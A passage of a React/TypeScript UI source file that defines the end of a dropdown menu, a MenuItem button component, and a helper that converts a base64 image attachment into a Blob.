        } overflow-y-auto rounded-md border border-neutral-200 bg-white py-1 shadow-xl dark:border-neutral-700 dark:bg-neutral-900`}
        style={{ maxHeight: 340 }}
      >
        {children}
      </div>
    </>
  );
}

function MenuItem({
  children,
  onClick,
  active,
  title,
}: {
  children: React.ReactNode;
  onClick: () => void | Promise<void>;
  active?: boolean;
  title?: string;
}) {
  return (
    <button
      title={title}
      onClick={onClick}
      className={`flex w-full items-center gap-1 px-3 py-1.5 text-left text-xs hover:bg-neutral-100 dark:hover:bg-neutral-800 ${
        active ? "text-accent-600 dark:text-accent-400" : ""
      }`}
    >
      {children}
    </button>
  );
}

/** Workspace-relative path for `abs`, or null if it is outside `root`. */
/** An image attachment from the backend as a Blob, for `prepareImage`. */
function imageBlob(img: ImageAttachment): Blob {
  const bin = atob(img.data);
  const bytes = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
  return new Blob([bytes], { type: img.mime });
}
